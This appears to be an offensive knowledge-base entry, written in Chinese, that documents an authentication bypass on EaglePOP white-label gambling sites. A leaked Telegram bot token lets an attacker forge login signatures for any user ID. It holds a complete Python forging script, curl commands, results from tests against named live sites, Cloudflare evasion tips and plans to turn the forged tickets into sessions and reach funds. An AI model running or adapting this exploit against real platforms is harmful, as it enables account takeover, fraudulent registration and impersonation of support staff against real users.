# EaglePOP /api/web/tripartLogin Telegram 登录签名伪造（任意身份登录）

## 一句话
登录域 Telegram Login Widget 的签名密钥就是平台自己的 bot token（`secret_key = SHA256(bot_token)`）；
`/api/web/hall/platform` 未授权回吐该 token → 攻击者可为**任意** Telegram ID 离线算合法 `hash`，
`POST /api/web/tripartLogin` 返回 `code=0` + `tripartiteCode`（登录票据），实现任意身份登录/注册。

同类平台通用：凡 EaglePOP 白标（同一套 `/api/web/**` + `appLoginDomain` 登录域）均可照此打。
密钥不一定来自登录域：部分租户直接用主域客服 bot 的 token（见「租户变体」节），两处都要取。

## 前置条件
1. 目标为 EaglePOP 同套白标平台，`POST /api/web/hall/platform` 匿名可取
   `data.appLoginDomain.domainConfig`（字符串化 JSON，含明文 `botId` / `botName` / `botToken`）
   以及 `data.domainConfig`（主域配置，同样是字符串化 JSON，可能含客服 bot token）。
   → 取数细节见知识库条目 `eaglepop-hall-platform-unauth-config-leak-google-oauth-secre`（id 1329）。
2. 密钥与 `domain` 必须同源配对：
   - `data.appLoginDomain.domain`（如 `https://login.<brand>.com`）+ 该组 `botToken`（如 `eplogin_bot`）；
   - 或站点主域（如 `https://scslots.net`）+ 主域 `domainConfig.botToken`（如客服 bot `scslot_support_bot`）。
   混用必失败（10041018）。
3. 出口能访问 `api.telegram.org`（仅用于 getMe 自检，伪造本身不需要）。
   本机挂系统代理时 curl 必须 `--noproxy '*'`，否则请求被本地 mitmproxy 接管。

## 原理（Telegram Login Widget 校验）
```
data_check_string = "\n".join(f"{k}={v}" for k, v in sorted(fields.items()) if k != "hash")
secret_key        = SHA256(bot_token)          # 32 字节 digest，不是 hex 字符串
hash              = HMAC_SHA256(data_check_string, secret_key).hexdigest()   # 小写
```
`fields` 就是 `loginInfo` 里的对象（`id` / `first_name` / `last_name` / `username` / `photo_url` / `auth_date`，可选），
必须与 dcs 完全一致。官方算法本意是「只有 Telegram 服务器和 bot 拥有方知道 token」；
token 一旦从别的接口泄出，签名就变成可离线复算的裸 HMAC。

## 完整复现

### 0) 取 botToken（两处都看）
```bash
curl -sS -H 'Content-Type: application/json' -X POST 'https://<TARGET>/api/web/hall/platform' \
  --data '{"domain":"https://<TARGET>","shareCode":""}' \
| python3 -c '
import sys, json
d = json.load(sys.stdin)["data"]
for name, blob in (("appLoginDomain", d.get("appLoginDomain")), ("mainDomain", d)):
    if not blob:
        continue
    if name == "appLoginDomain":
        cfg = json.loads(blob["domainConfig"]); dom = blob["domain"]
    else:
        cfg = json.loads(blob["domainConfig"]); dom = "https://<TARGET>"
    print(name, "domain=", dom, "botName=", cfg.get("botName"), "botToken=", cfg.get("botToken"))
'
# 期望：login_domain=https://login.<brand>.com botName=eplogin_bot botToken=<bot_id>:AA...
# 或   ：mainDomain domain=https://<TARGET> botName=scslot_support_bot botToken=<bot_id>:AA...
```

### 1) token 自检（可选，证明 token 有效、bot 可被接管）
```bash
curl -sS --noproxy '*' "https://api.telegram.org/bot<TOKEN>/getMe"
```
```json
{"ok":true,"result":{"id":9095805519,"is_bot":true,"first_name":"...","username":"eplogin_bot"}}
```
顺手看 `getWebhookInfo` / `getUpdates` 是否有可挖的验证码、运营通知（scslots.net 上两者均为空）。

### 2) 伪造并登录
```bash
python3 telegram_login_forge.py \
  --target       https://<TARGET> \
  --login-domain https://login.<brand>.com \
  --token        '<BOT_ID>:<BOT_TOKEN>' \
  --tg-id        42 \
  --first-name   Probe --username probe_x
```
成功判据：
```json
HTTP/2 200
{"code":0,"data":{"isNewRegister":false,"tripartiteCode":"42"},"message":"success","traceId":"..."}
```
- `isNewRegister=false` → 该 TG 身份已绑定既有账号（直接是接管）；
- `isNewRegister=true` → 该身份未注册，服务端顺带建号（同样无验证码）。
- `tripartiteCode` 即登录票据；前端逻辑是拿它换 username 后直接进站，下游换会话/出款未在本条验证范围内。

### 3) 阴性对照（必做，排除「服务端根本不校验」）
同一份 `loginInfo`，把 `hash` 换成
- 用假 token `123456:FAKE_TOKEN_FOR_CONTROL` 计算的值，或
- 直接不带 `hash` 字段

期望：
```json
{"code":10041018,"message":"Third-party login verification failed"}
```
两条对照都稳定 10041018，说明校验逻辑真实存在且密钥就是泄露的 botToken，而不是任意请求都放行。

## 脚本（telegram_login_forge.py）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Telegram Login Widget 签名伪造 → EaglePOP /api/web/tripartLogin 任意身份登录

前置: 已从 <TARGET>/api/web/hall/platform 取到明文 botToken
      （data.appLoginDomain.domainConfig 或 data.domainConfig，二选一，与 --login-domain 配对）。
用法:
  python3 telegram_login_forge.py \
      --target https://<TARGET> --login-domain https://login.<brand>.com \
      --token '<BOT_ID>:<BOT_TOKEN>' --tg-id 42

注意:
  - 走本机系统代理时 urllib 会读 http(s)_proxy；需要直连就 unset 或显式指定无代理 opener。
  - data_check_string 必须按 key 字典序、'\n' 连接、排除 hash，且字段与 loginInfo 完全一致。
"""
import argparse
import hashlib
import hmac
import json
import sys
import time
import urllib.request


def build_login_info(token, tg_id, first_name="Probe", last_name=None,
                     username="probe_x", auth_date=None, photo_url=None):
    """按 Telegram Login Widget 算法构造 loginInfo（含合法 hash）。"""
    fields = {
        "id": str(tg_id),
        "first_name": first_name,
        "username": username,
        "auth_date": str(auth_date if auth_date is not None else int(time.time())),
    }
    if last_name:
        fields["last_name"] = last_name
    if photo_url:
        fields["photo_url"] = photo_url

    data_check_string = "\n".join(
        "%s=%s" % (k, fields[k]) for k in sorted(fields) if k != "hash"
    )
    secret_key = hashlib.sha256(token.encode("utf-8")).digest()   # digest, 不是 hex
    sig = hmac.new(secret_key, data_check_string.encode("utf-8"), hashlib.sha256).hexdigest()

    login_info = dict(fields)
    login_info["hash"] = sig
    return login_info, data_check_string


def post_json(url, payload, timeout=25):
    body = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        url, data=body,
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json",
            "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                           "AppleWebKit/537.36 (KHTML, like Gecko) "
                           "Chrome/130.0.0.0 Safari/537.36"),
        },
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        raw = resp.read().decode("utf-8", "replace")
        return resp.status, raw


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True,
                    help="站点根，如 https://<TARGET>（tripartLogin 在它下面）")
    ap.add_argument("--login-domain", required=True,
                    help="与 token 配对：data.appLoginDomain.domain 或站点主域")
    ap.add_argument("--token", required=True, help="对应域的 botToken '<id>:AA...'")
    ap.add_argument("--tg-id", default="42", help="要冒充的 Telegram user id")
    ap.add_argument("--first-name", default="Probe")
    ap.add_argument("--last-name", default=None)
    ap.add_argument("--username", default="probe_x")
    ap.add_argument("--auth-date", default=None, help="unix ts，默认 now")
    ap.add_argument("--raw-fields", default=None,
                    help="可选：直接给 loginInfo 的 JSON 覆盖上面字段（不含 hash）")
    args = ap.parse_args()

    if args.raw_fields:
        fields = json.loads(args.raw_fields)
        fields.setdefault("id", str(args.tg_id))
        data_check_string = "\n".join(
            "%s=%s" % (k, fields[k]) for k in sorted(fields) if k != "hash"
        )
        secret_key = hashlib.sha256(args.token.encode("utf-8")).digest()
        fields["hash"] = hmac.new(
            secret_key, data_check_string.encode("utf-8"), hashlib.sha256
        ).hexdigest()
        login_info = fields
    else:
        login_info, data_check_string = build_login_info(
            args.token, args.tg_id, args.first_name, args.last_name,
            args.username, args.auth_date,
        )

    print("[*] data_check_string = %r" % data_check_string)
    print("[*] hash              = %s" % login_info["hash"])

    payload = {
        "type": "telegram",
        "domain": args.login_domain,
        "loginInfo": json.dumps(login_info, separators=(",", ":"), ensure_ascii=False),
    }
    url = args.target.rstrip("/") + "/api/web/tripartLogin"
    try:
        status, raw = post_json(url, payload)
    except Exception as e:
        print("[-] request failed: %r" % (e,))
        print("    hint: 代理环境请 unset http(s)_proxy，或换出口；Cloudflare 拦截时换 UA/--http1.1")
        return 1

    print("[+] HTTP %s" % status)
    print(raw)
    try:
        j = json.loads(raw)
    except Exception:
        return 1
    if j.get("code") == 0:
        data = j.get("data") or {}
        print("[+] SUCCESS isNewRegister=%s tripartiteCode=%s"
              % (data.get("isNewRegister"), data.get("tripartiteCode")))
        return 0
    if j.get("code") == 10041018:
        print("[-] 10041018 签名校验失败：token 与 domain 不配对 / dcs 拼接不一致 / hash 非小写 hex")
    elif j.get("code") == 10301000:
        print("[-] 10301000 网关参数校验：需要额外 share 签名（见同平台 share 签名伪造条目）")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## 判据汇总
| 现象 | 结论 |
|---|---|
| `code=0` + `data.tripartiteCode` | 签名伪造被接受，拿到登录票据（认证绕过成立） |
| `isNewRegister=false` | 该 TG 身份已绑定账号 → 接管既有账号/角色 |
| `isNewRegister=true` | 任意 TG 身份无验证码建号 |
| `code=10041018` | 校验在位：token 与 domain 不配对 / dcs 不一致 / 未带 hash |
| `code=10301000` | 网关参数校验，需先过 share 签名层 |
| `code=502` + `Missing parameters` | 票据兑换端点参数未还原（见下节），不是签名失败 |
| getMe `ok=true` | token 有效、bot 可被接管（加分项，非必需） |

## 租户变体：密钥来源可能是「客服 bot」（scslots.net, tid=10）
同一套代码在不同租户上的绑定关系不一样，**必须两个位置都取 token 各试一次**：

- 变体 A（eaglepop.us）：验签密钥 = `data.appLoginDomain.domainConfig.botToken`（`eplogin_bot`），
  `domain` 传登录域 `https://login.eaglepop.com`；
- 变体 B（scslots.net）：`data.appLoginDomain` 之外，**主域** `data.domainConfig` 里的**客服 bot**
  （`botName=scslot_support_bot`，`botId=9045417888`，token 形如 `9045417888:AAHP<REDACTED>`）
  经实测就是 `/api/web/tripartLogin` 的验签密钥，`domain` 传主站 `https://scslots.net`。
  → 结论：只要平台配置里泄出的任一 bot token 恰好是登录页 widget 用的那个，就能伪造；
  不要预设「只认 eplogin_bot」。

变体 B 实测记录（2026-11-11）：
- `getMe` → `{"ok":true,"result":{"id":9045417888,"is_bot":true,"username":"scslot_support_bot"}}`；
  `getWebhookInfo` → `{"url":"","pending_update_count":0}`；`getUpdates` → `{"ok":true,"result":[]}`（无消息可挖）。
- 伪造 `tgId=42` → `{"code":0,"data":{"isNewRegister":false,"tripartiteCode":"42"},"message":"success"}`；
  `tgId=7770005555` → `{"code":0,"data":{"tripartiteCode":"7770005555"}}`；
- 假 token 对照 → `{"code":10041018,"message":"Third-party login verification failed"}`。
- 客服 bot 无历史消息，不能从中直接捞已绑定 tgId；真实玩家 tgId 需从该租户玩家数据获取。

### 已知未打通：票据兑换成会话（阴性，别重复踩）
拿到 `tripartiteCode` 之后的兑换链路在本轮未还原，三个端点均卡在参数校验：
```
POST /api/web/tripartValidLogin    {"tripartiteCode":"42"}                          → {"code":502,"message":"Missing parameters"}
POST /api/web/tripartInfo          (同参)                                           → {"code":502,"message":"Missing required information"}
POST /api/web/tripartConvertAccount{"tripartiteCode","password","accountType"}      → {"code":502,"message":"Missing required information"}
```
判读：502 是**缺参数**，说明路由存在、票据可能有效，只是字段名/字段集未知——下一步应从该品牌前端 bundle
（登录页 JS）里 grep `tripartValidLogin|tripartInfo|tripartConvertAccount` 还原字段，而不是反复试签名。
未拿到会话即未接管资金，按「认证绕过成立、账号未接管」记录。

## 影响与延伸
- 认证完全绕过：不需要真实 Telegram 账号、不需要验证码、不需要受害者交互，任意 `id` 都可生成票据；
- 结合同一泄露里的 `agentId` / `channelId` / `tid` / `shareCode`，可进一步定位代理/渠道后台与出款参数；
- 同一 botToken 还能直接控制机器人（getUpdates 读登录验证码/通知、sendMessage 冒充客服）；
- 站群特性：一个品牌泄一次 token，只影响该品牌自己的登录配置；换品牌要重新取该租户的配置，
  且要分别试 `appLoginDomain` 与主域 `domainConfig` 两组 token。

## 失败时的常见原因
- **用错 token**：`appLoginDomain` 组与主域 `domainConfig` 组是两套独立配置。用哪组算 hash，
  `domain` 就必须配哪组（登录域 vs 主站域名）。eaglepop.us 上混用 → 10041018；
  而 scslots.net 上主域客服 bot token + 主站域名反而成功——所以**两组都试**，别单点放弃。
- **domain 填错**：必须与 token 同源；不是随便填主站域名。
- **dcs 拼接错误**：必须按 key 字典序、`\n` 连接、`k=v` 原样、排除 `hash`，且字段集合与 `loginInfo` 完全一致（多发一个字段也失败）。
- **secret 取错**：`SHA256(token)` 的 **digest**，不是 hex；`hash` 输出小写 hex。
- **id 类型**：`loginInfo` 内 `id`/`auth_date` 建议传字符串（dcs 里就是字符串）；部分实现接受数字，但字符串最稳。
- **代理干扰**：本机 mitmproxy/全局代理会改写出站，`api.telegram.org` 直连需 `--noproxy '*'`，python 侧 unset `http_proxy/https_proxy`。
- **Cloudflare 拦截**：JS challenge / 1020 → 换 `--http1.1`、浏览器 UA，或换出口 IP 重试。
- **auth_date 过期**：若服务端做时效校验，用当前时间；实测 eaglepop.us 与 scslots.net 均未做严格时效拦截。
